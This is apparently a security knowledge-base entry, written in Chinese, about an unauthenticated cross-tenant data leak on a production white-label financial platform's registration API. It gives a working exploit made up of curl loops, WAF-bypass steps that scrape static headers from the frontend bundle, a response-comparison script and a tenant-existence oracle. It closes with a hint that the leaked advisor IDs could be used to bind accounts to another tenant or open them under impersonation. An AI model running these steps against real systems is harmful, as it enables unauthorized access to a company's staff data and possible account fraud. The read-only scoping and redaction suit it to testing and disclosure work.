# 白标平台 Cadastro 网关 assessor-white-label：客户端自选租户读他方投顾目录

## 结论
`GET https://<product>.production.api.<org>.systems/api/v1/Cadastro/assessor-white-label?whiteLabel=<slug>&api-version=1.0`

零凭据（无 Cookie / 无 JWT / 无 Authorization，只有前端硬编码静态头）即可按**调用方自选的租户 slug**
取回该租户的投顾/员工目录。服务端既没有「调用者是谁」的概念，也没有「调用者可以看哪个租户」的校验，
租户隔离完全依赖客户端传参。

实测（同一台生产主机，同批请求）：

| whiteLabel 取值 | HTTP | 长度 | assessores 条数 |
|---|---|---|---|
| `<tenant-a>`（合作方银行系） | 200 | 444 B | 2（含 idAssessor 12310、13451；filial 904） |
| `<tenant-b>`（该合作方的数字化投顾子品牌） | 200 | 1358 B | 8（2 个机构号 + 6 名自然人；filial 412/602） |
| 默认租户 slug | 200 | 193 B | 0 |
| 另一租户 slug | 200 | 193 B | 0 |
| 随机不存在串 | 200 | 193 B | 0 |

后三发响应**逐字节相同**（sha256 一致），证明不是「所有 slug 都回同一份数据」的通用回显，
而是真的按租户参数过滤：有数据 / 无数据由 slug 决定。

再与默认租户目录做差集：`GET /api/v1/Cadastro/assessor`（不带宽标参数）返回 697 条、79,884 B；
上表 10 个 idAssessor 里只有 1 个出现在这 697 条中，其余 9 个（含对方机构号本身）**都不在**公开目录内
⇒ `assessor-white-label` 是绕过默认目录、直接读他方白标租户人事结构的**独立入口**，不是同一份数据的换个写法。

## 前置条件
- `.NET/ASP.NET Core` 风格独立 API 网关，host 形如 `<product>.production.api.<org>.systems`，业务前缀 `/api/v1/Cadastro`。
- 443 公网可达；Akamai 边缘前置。
- 零账号、零 Cookie、零 JWT。
- 至少一枚「伪鉴权」静态头（公开前端 bundle 内硬编码，**不是凭据**，随构建版本轮换）：
  - `X-Web-Version: <version>`（实测 1.3.14）—— 必需
  - `X-Origin-ID: <32/64 hex>`（实测 39ba1b3d…）—— 部分验证批次必需；若只带 Web-Version + 浏览器 Origin/Referer 已 200，则可省
  缺少它们时被边缘按规则打回 403 / 约 444 B `Access Denied` —— 那是 WAF，不是业务鉴权。
- 租户 slug 不盲猜：从公开前端 bundle 的白标子域/租户映射里提取（形如 `<brand>`、`<brand>-<sub>`）。

## 复现

```bash
HOST=<product>.production.api.<org>.systems
WEBV=$(curl -sS --noproxy '*' "https://<frontend>/main.js" | grep -oE 'X-Web-Version[^,;]{0,40}' | head -1)  # 版本号现场取
ORIGIN_ID=<从 bundle grep 出的 X-Origin-ID，可先不填>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 无参定性：期望 400 + "The whiteLabel field is required."
curl -sS --noproxy '*' -w '\n%{http_code} %{size_download}\n' -A "$UA" \
  -H "X-Web-Version: $WEBV" \
  "https://$HOST/api/v1/Cadastro/assessor-white-label?api-version=1.0"

for WL in <tenant-a> <tenant-b> <default-tenant> <other-tenant> sec-nonexistent-$RANDOM; do
  sleep 3
  curl -sS --noproxy '*' -D - -o "wl_$WL.json" \
    -H 'Accept: application/json, text/plain, */*' \
    -H "X-Web-Version: $WEBV" \
    -H "X-Origin-ID: $ORIGIN_ID" \
    -H "Origin: https://<frontend>" \
    -H "Referer: https://<frontend>/" \
    -A "$UA" \
    "https://$HOST/api/v1/Cadastro/assessor-white-label?whiteLabel=$WL&api-version=1.0" \
  | grep -Ei 'HTTP/|content-length'
  printf '%-24s %s\n' "$WL" "$(sha256sum "wl_$WL.json" | cut -c1-16) $(wc -c <"wl_$WL.json")B"
done
```

```python
# 汇总判据：条数 / 字节 / 哈希 / 是否含默认目录里没有的 id
import json, glob, hashlib
def info(p):
    b = open(p, 'rb').read()
    try:
        d = json.loads(b)
        arr = d.get('assessores', d if isinstance(d, list) else [])
    except Exception:
        arr = []
    ids = [x.get('idAssessor', x.get('id')) for x in arr]
    return len(b), hashlib.sha256(b).hexdigest()[:16], len(arr), ids
for p in sorted(glob.glob('wl_*.json')):
    print(p, *info(p))
```

实测回显（已泛化、人名脱敏）：

```
HTTP/2 400  111 B   # 无 whiteLabel
{"input":{"whiteLabel":["The whiteLabel field is required."]},
 "messages":["The whiteLabel field is required."]}

HTTP/2 200  content-length: 444                    # whiteLabel=<tenant-a>
{"idFilialAssessor":0,"nmAFilial":null,...,
 "assessores":[{"idAssessor":12310,"nmAssessor":"<REDACTED 机构名>","ativo":true,
                "visivelCadastro":false,"idFilialAssessor":904,"inAai":false},
               {"idAssessor":13451,"nmAssessor":"<REDACTED>",...}]}

HTTP/2 200  content-length: 1358                   # whiteLabel=<tenant-b>
"assessores": 8 条 = 2 个机构号(filial 412/602) + 6 名自然人投顾(姓名/<REDACTED>)

HTTP/2 200  content-length: 193                    # 默认 / 其它租户 / 随机串
{"assessores":[]}                                  # 三发 sha256 完全一致
```

## 补证：规模、字段校验与租户 oracle（同日第二次独立验证）

同一主机第二次独立复测（只带 `X-Web-Version: 1.3.14` + 浏览器 Origin/Referer，未带 `X-Origin-ID` 亦通，
全只读 GET、低频 3s）：

| whiteLabel | HTTP | 长度 | assessores | 说明 |
|---|---|---|---|---|
| （不带参数） | 400 | 111 B | — | `The whiteLabel field is required.` ⇒ 路由真实、匿名可达、字段级服务端校验 |
| `<tenant-a>`（大型银行系） | 200 | 127,918 B | **931** | 其中 **923 条** idAssessor 不在公开 697 条目录内；**923 条** `visivelCadastro=false`（对客户隐藏的内部投顾） |
| `<tenant-b>` | 200 | 1,358 B | 8 | 全部隐藏，含 2 个机构号 + 6 名自然人 |
| `<tenant-c>` | 200 | 1,166 B | 7 | 6 条不在公开目录 |
| `<tenant-d>` | 200 | — | 3 | — |
| `<tenant-e>` | 200 | — | 2 | — |
| `<default-tenant>` | 200 | 444 B | 2 | 默认租户自身也匿名可读 |
| 不存在键 / 已知无投顾租户 | 200 | 193 B | 0 | sha `b88d4e29…`，彼此逐字节相同 |

由此新增三条判据：

1. **先打无参**是最省事的定性：400 + required 字段错误同时证明「端点存在 / 匿名可达 / 参数被服务端校验」，
   一步排除 401/74B 全局会话过滤器、404 路径错、以及纯静态回显。
2. **193B 空数组可当租户键存在性 oracle**：真实租户返回从 2 条到 931 条的分层结果，与 193B 空数组界限清晰，
   说明差异来自租户过滤而非统一伪影。注意它只区分到「该租户有/无投顾」，不要据此展开全量枚举。
3. **同前缀不带白标参数的 `/api/v1/Cadastro/assessor` 忽略 `whiteLabel`**：加任意参数后响应仍是 79,884 B、
   sha `ec8043588798…`，与公开基线**逐字节相同** ⇒ 租户过滤只存在于 `-white-label` 路由，不能用它做对照基线以外的判断。

另：租户 slug **大小写不敏感**（`SICOOB` 与 `sicoob` 同 sha `587feec6dbe8…`），大小写变体不增加覆盖面。

## 判据（三条全过才成立）
1. 至少两个**不同 slug** 返回**不同**字节长度 / 不同 sha256 / 不同 assessores 条数，且数组非空。
2. 这些 `idAssessor` **不存在**于默认租户 `GET /api/v1/Cadastro/assessor` 的全量目录中（做差集，而不是只看条数）。
3. 阴性对照成立：默认租户 slug、另一个已知租户 slug、随机不存在串三者返回**逐字节相同**的空数组
   ⇒ 排除「所有输入都回同一份数据」的假阳性，也排除「随便一个串就报错」的假阴性。

## 失败原因对照
| 现象 | 判断 |
|---|---|
| 400 + `The whiteLabel field is required.` | 参数名/前缀正确，属正常起点；补上 whiteLabel 继续 |
| 403 + ~444 B `Access Denied` | 缺 X-Web-Version / X-Origin-ID / Origin-Referer，或 Akamai 规则命中；补头重试，不要当端点不存在 |
| 404 | 路径前缀/大小写错（`Cadastro`），或该产品线未部署该端点 |
| 所有 slug（含非空的那个）都返回 `{"assessores":[]}` | slug 无效，或租户参数名不是 `whiteLabel`；回前端 bundle 重新抠 |
| 所有 slug 返回同一份非空数据 | 通用回显 / 缓存放回，不能计为跨租户读取 |
| 200 且响应与基线逐字节相同 | 该端点忽略租户参数（如 `/assessor`），不是跨租户入口 |
| 200 但 body 是登录跳转 JSON / HTML | 环境已补业务鉴权（修复态） |
| 本机走了系统代理出现假 200 | `curl --noproxy '*'`，requests 用 `trust_env=False` |

## 边界与处置
- 只读 GET；不猜 id、不写。
- 泄露内容是「机构名/投顾姓名 + 分支机构号 + 内部主键」，不含 CPF/邮箱/电话，按**内部人员目录跨租户越权披露**定级（本例 medium），
  不要对外宣称 PII 泄露。
- 入库/外发前把真实人名与机构名替换为 `<REDACTED>`。
- 只选取 1–2 个租户做证明即可，不要遍历全部 slug，避免无谓扩大接触面。

## 关联
- 同主机、同一族但**不同缺陷**：默认租户 `GET /api/v1/Cadastro/assessor` 匿名返回 697 条投顾目录
  → 知识库 `genial-plataforma-cadastro-assessor-unauth-directory-enum`（kb 1647）。
  两者独立：前者是「目录端点漏配鉴权」，本条是「带租户参数的端点不校验租户归属」。
- 同主机 `/swagger/vN/swagger.json` 匿名可读
  → `dotnet-swashbuckle-swagger-unauth-openapi-full-leak-cadastro`，可先读 OpenAPI 找同族带租户参数的端点再逐个用本条的对照法验证。
- **后续利用线索（本条未验证）**：泄露出的隐藏 `idAssessor` 可作为该平台按 Assessor 外键裁决的建号/开户类接口入参，
  为绑定他租户投顾或冒名开户提供前置（对应 fact#59592）。此类写面必须单独验证其鉴权与归属校验，
  不要把「能拿到 id」直接等同于「能开户」。